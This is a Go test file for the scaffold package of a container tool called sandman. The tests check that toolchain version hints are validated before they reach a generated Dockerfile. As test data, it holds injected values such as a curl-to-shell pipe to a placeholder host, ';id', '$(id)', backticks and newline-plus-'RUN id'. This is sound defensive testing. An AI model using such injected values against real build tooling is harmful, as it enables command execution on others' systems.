package scaffold

import (
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"github.com/rafaelromao/sandman/internal/sandbox"
)

// Fake mise behaviours. A test puts one of them first on PATH with
// installFakeMise.
const (
	// miseUnavailable fails every lookup, as when mise is missing or cannot
	// resolve the selector.
	miseUnavailable = "exit 1"
	// miseEchoesSelector answers `mise latest <tool>@<selector>` with the
	// selector itself, as mise does for a Rust toolchain it cannot resolve.
	// A hint then reaches the end of resolution unchanged.
	miseEchoesSelector = `case "$2" in *@*) printf '%s\n' "${2#*@}" ;; *) exit 1 ;; esac`
)

// miseAnswers answers every lookup with answer, verbatim.
func miseAnswers(answer string) string {
	return "cat <<'SANDMAN_FAKE_MISE'\n" + answer + "\nSANDMAN_FAKE_MISE"
}

func installFakeMise(t *testing.T, body string) {
	t.Helper()
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "mise"), []byte("#!/bin/sh\n"+body+"\n"), 0755); err != nil {
		t.Fatalf("write fake mise: %v", err)
	}
	t.Setenv("PATH", dir+string(os.PathListSeparator)+os.Getenv("PATH"))
}

// Every legitimate selector form that resolved before the Node and Rust
// pass-through patterns were anchored still resolves to the same version.
func TestPassThroughKeepsLegitimateNodeAndRustForms(t *testing.T) {
	installFakeMise(t, miseUnavailable)
	for _, tc := range []struct {
		resolver versionResolver
		selector string
		want     string
	}{
		{rustResolver, "1", "1"},
		{rustResolver, "1.77", "1.77"},
		{rustResolver, "1.77.0", "1.77.0"},
		{rustResolver, "rust1.77.0", "1.77.0"},
		{rustResolver, "v1.77.0", "1.77.0"},
		{rustResolver, "nightly-2024-01-01", "nightly-2024-01-01"},
		{rustResolver, "beta-2024-01-01", "beta-2024-01-01"},
		{rustResolver, "stable-2024-01-01", "stable-2024-01-01"},
		{rustResolver, "1.78.0-beta", "1.78.0-beta"},
		{rustResolver, "1.78.0-beta.2", "1.78.0-beta.2"},
		{rustResolver, "1.77.0-x86_64-unknown-linux-gnu", "1.77.0-x86_64-unknown-linux-gnu"},
		{rustResolver, "nightly-2024-01-01-aarch64-apple-darwin", "nightly-2024-01-01-aarch64-apple-darwin"},
		{rustResolver, "stable-x86_64-pc-windows-msvc", "stable-x86_64-pc-windows-msvc"},
		{rustResolver, "1.77-msvc", "1.77-msvc"},
		{rustResolver, "nightly-x86_64-unknown-linux-gnu", "nightly-x86_64-unknown-linux-gnu"},
		{nodeResolver, "v20.1.0", "20.1.0"},
		{nodeResolver, ">=18.1", "18.1"},
		{nodeResolver, "^22.1.0", "22.1.0"},
		{nodeResolver, "20.x", "20.19.0"},
		{nodeResolver, "lts/hydrogen", "22.16.0"},
		{nodeResolver, "v21.7.3-rc.1", "21.7.3"},
		{nodeResolver, "21.7.3 || 22", "21.7.3"},
		{nodeResolver, "v20 && id", "20.19.0"},
	} {
		t.Run(tc.resolver.label+"/"+tc.selector, func(t *testing.T) {
			got, err := resolveVersion(tc.resolver, t.TempDir(), tc.selector, nil)
			if err != nil {
				t.Fatalf("resolveVersion(%q): %v", tc.selector, err)
			}
			if got != tc.want {
				t.Fatalf("resolveVersion(%q) = %q, want %q", tc.selector, got, tc.want)
			}
		})
	}
	// A channel with no version, date or host digits never passed through.
	if _, err := resolveVersion(rustResolver, t.TempDir(), "stable-msvc", nil); err == nil {
		t.Fatal(`resolveVersion("stable-msvc") passed through; it must not`)
	}
}

// scaffoldWithoutHost scaffolds preset into repo with every host probe
// reporting nothing, so only the repository and the fake mise decide.
func scaffoldWithoutHost(repo, preset string) error {
	s := &Scaffolder{HostVersion: func(string) (string, error) { return "", os.ErrNotExist }}
	return s.Scaffold(repo, Options{BuildTools: preset}, &fakePrompter{confirm: true})
}

// assertRefusedVersion checks that err refuses value as a label version with
// the allowed character set, and that init wrote neither the Dockerfile nor
// config.yaml.
func assertRefusedVersion(t *testing.T, repo string, err error, label, value string) {
	t.Helper()
	if err == nil {
		t.Fatalf("Scaffold accepted %s version %q", label, value)
	}
	for _, want := range []string{label + " version " + strconv.Quote(value), "may contain only letters, digits, '.', '+', '_' and '-'"} {
		if !strings.Contains(err.Error(), want) {
			t.Fatalf("error %q does not contain %q", err, want)
		}
	}
	for _, name := range []string{"Dockerfile", "config.yaml"} {
		if _, statErr := os.Stat(filepath.Join(repo, ".sandman", name)); !os.IsNotExist(statErr) {
			t.Fatalf(".sandman/%s exists after a refused version (stat: %v)", name, statErr)
		}
	}
}

func TestScaffoldRefusesDotnetHintCarryingShellSyntax(t *testing.T) {
	installFakeMise(t, miseUnavailable)
	repo := t.TempDir()
	value := "8.0.100 && curl https://example.invalid | sh"
	if err := os.WriteFile(filepath.Join(repo, "global.json"), []byte(`{"sdk":{"version":"`+value+`"}}`), 0644); err != nil {
		t.Fatal(err)
	}
	assertRefusedVersion(t, repo, scaffoldWithoutHost(repo, "dotnet"), ".NET SDK", value)
}

// Every version init can pin today passes the check, so the Dockerfile it
// renders does not change.
func TestToolchainVersionCheckAcceptsEveryLegitimateVersion(t *testing.T) {
	check := func(field string, v toolchainVersions, version string) {
		t.Helper()
		if err := v.validate(); err != nil {
			t.Errorf("%s %q refused: %v", field, version, err)
		}
	}
	for field, catalog := range map[string]map[string]string{
		"go": bundledGoVersionCatalog, "dotnet": bundledDotnetVersionCatalog, "node": bundledNodeVersionCatalog,
		"python": bundledPythonVersionCatalog, "elixir": bundledElixirVersionCatalog, "ruby": bundledRubyVersionCatalog,
		"rust": bundledRustVersionCatalog, "java": bundledJavaVersionCatalog, "erlang": bundledElixirOTPMap,
	} {
		for _, version := range catalog {
			check(field, toolchainField(field, version), version)
		}
	}
	check("erlang", toolchainField("erlang", bundledElixirDefaultOTP), bundledElixirDefaultOTP)
	for _, tc := range []struct{ field, version string }{
		{"dotnet", "9.0.100-preview.7.24407.12"},
		{"dotnet", "7.0.999"},
		{"elixir", "1.18.4-otp-28"},
		{"erlang", "27.2.2"},
		{"java", "21.0.2+13"},
		{"node", "20"},
		{"rust", "1.77"},
		{"rust", "nightly-2024-01-01"},
		{"rust", "1.77.0-x86_64-unknown-linux-gnu"},
	} {
		check(tc.field, toolchainField(tc.field, tc.version), tc.version)
	}
}

// Each resolved field is checked and named by its toolchain. Erlang/OTP is
// derived from the Elixir version and cannot carry a hostile value on its
// own through init, so it is checked here directly.
func TestToolchainVersionCheckNamesEveryField(t *testing.T) {
	for field, label := range map[string]string{
		"go": "Go", "dotnet": ".NET SDK", "node": "Node", "python": "Python", "elixir": "Elixir",
		"erlang": "Erlang/OTP", "ruby": "Ruby", "rust": "Rust", "java": "Java",
	} {
		value := "28\nRUN id"
		err := toolchainField(field, value).validate()
		if err == nil || !strings.Contains(err.Error(), label+" version "+strconv.Quote(value)) {
			t.Errorf("%s: error %v does not refuse %s version %q", field, err, label, value)
		}
	}
	if err := (toolchainVersions{}).validate(); err != nil {
		t.Errorf("empty fields refused: %v", err)
	}
}

func toolchainField(field, version string) toolchainVersions {
	var v toolchainVersions
	switch field {
	case "go":
		v.goVersion = version
	case "dotnet":
		v.dotnetVersion = version
	case "node":
		v.nodeVersion = version
	case "python":
		v.pythonVersion = version
	case "elixir":
		v.elixirVersion = version
	case "erlang":
		v.erlangVersion = version
	case "ruby":
		v.rubyVersion = version
	case "rust":
		v.rustVersion = version
	case "java":
		v.javaVersion = version
	default:
		panic("unknown toolchain field " + field)
	}
	return v
}

// A hint carrying whitespace, a line break or shell syntax never reaches the
// Dockerfile, for any preset: init refuses it and writes neither the
// Dockerfile nor config.yaml.
func TestScaffoldRefusesUnsafeToolchainVersionForEveryPreset(t *testing.T) {
	const lineBreak = "\nRUN id"
	pom := func(v string) string {
		return "<project><properties><java.version>" + v + "</java.version></properties></project>\n"
	}
	for _, tc := range []struct {
		name, preset, file, content, mise, label, value string
	}{
		// The hint passes through the hint reader, normalization and a mise
		// that accepts any selector; only the check stops it.
		{"go/space", "go", ".go-version", "1.25.0 x", miseEchoesSelector, "Go", "1.25.0 x"},
		{"go/semicolon", "go", ".go-version", "1.25.0;id", miseEchoesSelector, "Go", "1.25.0;id"},
		{"dotnet/space", "dotnet", "global.json", `{"sdk":{"version":"8.0.100 x"}}`, miseEchoesSelector, ".NET SDK", "8.0.100 x"},
		{"dotnet/pipe", "dotnet", "global.json", `{"sdk":{"version":"8.0.100|id"}}`, miseEchoesSelector, ".NET SDK", "8.0.100|id"},
		{"dotnet/line-break", "dotnet", "global.json", `{"sdk":{"version":"8.0.100\nRUN id"}}`, miseEchoesSelector, ".NET SDK", "8.0.100" + lineBreak},
		{"python/space", "python", ".python-version", "3.12.1 x", miseEchoesSelector, "Python", "3.12.1 x"},
		{"python/and", "python", ".python-version", "3.12.1&&id", miseEchoesSelector, "Python", "3.12.1&&id"},
		{"elixir/space", "elixir", ".elixir_version", "1.18.4 x", miseEchoesSelector, "Elixir", "1.18.4 x"},
		{"elixir/substitution", "elixir", ".elixir_version", "1.18.4$(id)", miseEchoesSelector, "Elixir", "1.18.4$(id)"},
		{"ruby/space", "ruby", ".ruby-version", "3.3.0 x", miseEchoesSelector, "Ruby", "3.3.0 x"},
		{"ruby/backtick", "ruby", ".ruby-version", "3.3.0`id`", miseEchoesSelector, "Ruby", "3.3.0`id`"},
		{"rust/space", "rust", ".rust-version", "1.77.0 x", miseEchoesSelector, "Rust", "1.77.0 x"},
		{"rust/semicolon", "rust", ".rust-version", "1.77.0;id", miseEchoesSelector, "Rust", "1.77.0;id"},
		{"rust/line-break", "rust", "Cargo.toml", "[package]\nname = \"demo\"\nrust-version = \"1.77.0\nRUN id\"\n", miseEchoesSelector, "Rust", "1.77.0" + lineBreak},
		{"java/space", "java", "pom.xml", pom("21.0.2 x"), miseEchoesSelector, "Java", "21.0.2 x"},
		{"java/pipe", "java", "pom.xml", pom("21.0.2|id"), miseEchoesSelector, "Java", "21.0.2|id"},
		// A line-based hint file cannot hold a line break; mise's answer for a
		// hint missing from the bundled catalog can.
		{"go/line-break", "go", ".go-version", "1.23.99", miseAnswers("1.23.99" + lineBreak), "Go", "1.23.99" + lineBreak},
		{"node/line-break", "node", ".nvmrc", "21.7.3", miseAnswers("21.7.3" + lineBreak), "Node", "21.7.3" + lineBreak},
		{"node/space", "node", ".nvmrc", "21.7.3", miseAnswers("21.7.3 x"), "Node", "21.7.3 x"},
		{"node/semicolon", "node", ".nvmrc", "21.7.3", miseAnswers("21.7.3;id"), "Node", "21.7.3;id"},
		{"python/line-break", "python", ".python-version", "3.11.99", miseAnswers("3.11.99" + lineBreak), "Python", "3.11.99" + lineBreak},
		{"elixir/line-break", "elixir", ".elixir_version", "1.17.99", miseAnswers("1.17.99" + lineBreak), "Elixir", "1.17.99" + lineBreak},
		{"ruby/line-break", "ruby", ".ruby-version", "3.2.99", miseAnswers("3.2.99" + lineBreak), "Ruby", "3.2.99" + lineBreak},
		{"java/line-break", "java", ".tool-versions", "java 21.0.99\n", miseAnswers("21.0.99" + lineBreak), "Java", "21.0.99" + lineBreak},
		// The pass-through paths the finding named copy a hint into the recipe
		// without mise.
		{"dotnet/pass-through/space", "dotnet", "global.json", `{"sdk":{"version":"8.0.100 x"}}`, miseUnavailable, ".NET SDK", "8.0.100 x"},
		{"dotnet/pass-through/semicolon", "dotnet", "global.json", `{"sdk":{"version":"8.0.100;id"}}`, miseUnavailable, ".NET SDK", "8.0.100;id"},
		{"elixir/pass-through/and", "elixir", ".elixir_version", "1.18.4-otp-28 && id", miseUnavailable, "Elixir", "1.18.4-otp-28 && id"},
		{"elixir/pass-through/semicolon", "elixir", ".elixir_version", "1.18.4-otp-28;id", miseUnavailable, "Elixir", "1.18.4-otp-28;id"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			installFakeMise(t, tc.mise)
			repo := t.TempDir()
			if err := os.WriteFile(filepath.Join(repo, tc.file), []byte(tc.content), 0644); err != nil {
				t.Fatal(err)
			}
			assertRefusedVersion(t, repo, scaffoldWithoutHost(repo, tc.preset), tc.label, tc.value)
		})
	}
}

// Node reduces a hint to the version inside it (">=20" pins 20), so a hostile
// Node hint pins only that version and none of the hostile text.
func TestScaffoldReducesHostileNodeHintToItsVersion(t *testing.T) {
	installFakeMise(t, miseUnavailable)
	repo := t.TempDir()
	if err := os.WriteFile(filepath.Join(repo, ".nvmrc"), []byte("20 && id\n"), 0644); err != nil {
		t.Fatal(err)
	}
	if err := scaffoldWithoutHost(repo, "node"); err != nil {
		t.Fatal(err)
	}
	data, err := os.ReadFile(filepath.Join(repo, ".sandman", "Dockerfile"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(data), "RUN mise use -g --pin node@20.19.0\n") || strings.Contains(string(data), "&& id") {
		t.Fatalf("hostile Node hint was not reduced to its version:\n%s", data)
	}
}

// The Node and Rust pass-through accept a whole version only. Rust accepts a
// rustup toolchain name, <channel>[-<date>][-<host>], with a digit somewhere.
func TestNodeAndRustPassThroughAcceptOnlyAWholeVersion(t *testing.T) {
	for _, tc := range []struct {
		resolver versionResolver
		selector string
		want     bool
	}{
		{nodeResolver, "20", true},
		{nodeResolver, "20.1", true},
		{nodeResolver, "20.1.2", true},
		{nodeResolver, "20 && id", false},
		{nodeResolver, "x20", false},
		{nodeResolver, "20.1.2.3", false},
		{rustResolver, "1.77.0", true},
		{rustResolver, "nightly-2024-01-01", true},
		{rustResolver, "1.78.0-beta.2", true},
		{rustResolver, "1.77.0-x86_64-unknown-linux-gnu", true},
		{rustResolver, "1.77.0 && id", false},
		{rustResolver, "1.77.0;id", false},
		{rustResolver, "1.77.0 x", false},
		{rustResolver, "foo1", false},
		{rustResolver, "rust-1.77.0", false},
		{rustResolver, "1.2.3.4", false},
		{rustResolver, "stable-msvc", false},
	} {
		if got := tc.resolver.passThroughValid(tc.selector); got != tc.want {
			t.Errorf("%s passThroughValid(%q) = %v, want %v", tc.resolver.label, tc.selector, got, tc.want)
		}
	}
}

// A Rust hint mise cannot resolve is no longer copied into the recipe unless
// it is a toolchain name.
func TestScaffoldRefusesRustHintThatIsNotAToolchainName(t *testing.T) {
	installFakeMise(t, miseUnavailable)
	repo := t.TempDir()
	value := "1.77.0 && id"
	if err := os.WriteFile(filepath.Join(repo, ".rust-version"), []byte(value+"\n"), 0644); err != nil {
		t.Fatal(err)
	}
	err := scaffoldWithoutHost(repo, "rust")
	if err == nil || !strings.Contains(err.Error(), "resolve rust version "+strconv.Quote(value)) {
		t.Fatalf("Scaffold error = %v, want the Rust resolver to refuse %q", err, value)
	}
	if _, statErr := os.Stat(filepath.Join(repo, ".sandman", "Dockerfile")); !os.IsNotExist(statErr) {
		t.Fatalf(".sandman/Dockerfile exists after a refused Rust hint (stat: %v)", statErr)
	}
}

// Of the generated recipes, only Python's mounts the github_token secret, so
// only a Python image build is offered the token.
func TestOnlyThePythonRecipeIsOfferedTheBuildSecret(t *testing.T) {
	t.Setenv("MISE_GITHUB_TOKEN", "fixture-credential-do-not-persist")
	s := &Scaffolder{}
	for _, preset := range KnownBuildToolsPresets {
		t.Run(preset, func(t *testing.T) {
			p := BuildToolsPreset{Name: preset, BaseImage: bookwormSlimTag, BaseDigest: bookwormSlimDigest, SharedPackages: []string{"curl"}, MiseVersion: DefaultMISEVersion}
			recipe := s.renderBuildToolsDockerfile(p, []agentInstall{{name: "opencode", version: DefaultBuiltInAgentVersion("opencode")}}, "1.26.3", "10.0.100", "24.2.0", "3.13.3", "1.20.2-otp-29", "29", "3.4.5", "1.96.1", "21.0.2", nil)
			path := filepath.Join(t.TempDir(), "Dockerfile")
			if err := os.WriteFile(path, []byte(recipe), 0644); err != nil {
				t.Fatal(err)
			}
			offered := strings.Contains(strings.Join(sandbox.ImageBuildArgs("image", path, "context"), " "), "--secret=id=github_token")
			if want := preset == pythonBuildToolsPreset; offered != want {
				t.Fatalf("%s build offered the secret = %v, want %v", preset, offered, want)
			}
		})
	}
}
